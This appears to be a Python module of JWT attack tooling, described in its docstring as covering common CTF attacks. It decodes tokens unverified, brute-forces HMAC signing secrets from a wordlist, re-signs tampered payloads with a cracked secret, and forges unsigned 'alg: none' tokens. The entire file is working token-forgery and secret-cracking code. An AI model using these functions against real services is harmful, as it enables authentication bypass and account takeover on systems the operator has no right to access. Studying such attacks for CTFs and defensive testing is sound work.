"""JWT tooling: decode, crack the HMAC secret, forge/modify, and alg:none.

Dependency-light (stdlib hashlib/hmac/base64/json) so it always works. Covers
the common CTF JWT attacks:
- decode header/payload without verifying,
- brute the HS256/384/512 secret against a wordlist,
- re-sign a (modified) payload with a known/cracked secret,
- the ``alg: none`` forgery (unsigned token accepted by buggy verifiers).
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
from dataclasses import dataclass
from pathlib import Path

_ALGOS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}


def _b64url_decode(seg: str) -> bytes:
    pad = "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg + pad)


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


@dataclass
class JWT:
    header: dict
    payload: dict
    signature: bytes
    raw: str

    @property
    def alg(self) -> str:
        return self.header.get("alg", "")

    @property
    def signing_input(self) -> bytes:
        h, p, _ = self.raw.split(".", 2)
        return f"{h}.{p}".encode()


def decode(token: str) -> JWT:
    """Decode a JWT without verifying its signature."""
    parts = token.strip().split(".")
    if len(parts) < 2:
        raise ValueError("not a JWT (need at least header.payload)")
    header = json.loads(_b64url_decode(parts[0]))
    payload = json.loads(_b64url_decode(parts[1]))
    sig = _b64url_decode(parts[2]) if len(parts) > 2 and parts[2] else b""
    return JWT(header=header, payload=payload, signature=sig, raw=token)


def _sign_hs(signing_input: bytes, secret: bytes, algo: str) -> bytes:
    return hmac.new(secret, signing_input, _ALGOS[algo]).digest()


def sign(header: dict, payload: dict, secret: str | bytes, algo: str | None = None) -> str:
    """Build and HMAC-sign a JWT with a known secret."""
    algo = algo or header.get("alg", "HS256")
    if algo not in _ALGOS:
        raise ValueError(f"sign supports HS256/384/512, not {algo!r}")
    header = {**header, "alg": algo}
    secret_b = secret.encode() if isinstance(secret, str) else secret
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    sig = _sign_hs(f"{h}.{p}".encode(), secret_b, algo)
    return f"{h}.{p}.{_b64url_encode(sig)}"


def verify(token: str, secret: str | bytes) -> bool:
    """Verify an HS* token's signature against a secret."""
    try:
        jwt = decode(token)
    except (ValueError, json.JSONDecodeError):
        return False
    if jwt.alg not in _ALGOS:
        return False
    secret_b = secret.encode() if isinstance(secret, str) else secret
    expected = _sign_hs(jwt.signing_input, secret_b, jwt.alg)
    return hmac.compare_digest(expected, jwt.signature)


@dataclass
class CrackResult:
    found: bool
    secret: str | None = None
    tried: int = 0


def crack_secret(token: str, wordlist: str | Path) -> CrackResult:
    """Brute the HS* signing secret against a wordlist."""
    jwt = decode(token)
    if jwt.alg not in _ALGOS:
        return CrackResult(found=False)
    path = Path(wordlist)
    if not path.exists():
        return CrackResult(found=False)
    tried = 0
    with path.open("rb") as fh:
        for raw in fh:
            secret = raw.rstrip(b"\r\n")
            tried += 1
            if hmac.compare_digest(_sign_hs(jwt.signing_input, secret, jwt.alg), jwt.signature):
                return CrackResult(found=True, secret=secret.decode("latin-1"), tried=tried)
    return CrackResult(found=False, tried=tried)


def modify(token: str, secret: str | bytes, changes: dict, algo: str | None = None) -> str:
    """Apply ``changes`` to the payload and re-sign with ``secret``."""
    jwt = decode(token)
    payload = {**jwt.payload, **changes}
    return sign(jwt.header, payload, secret, algo or jwt.alg)


def forge_none(token: str, changes: dict | None = None) -> str:
    """The ``alg: none`` attack: rebuild the token with alg=none and an empty
    signature (buggy verifiers accept it as authentic)."""
    jwt = decode(token)
    header = {**jwt.header, "alg": "none"}
    payload = {**jwt.payload, **(changes or {})}
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}."
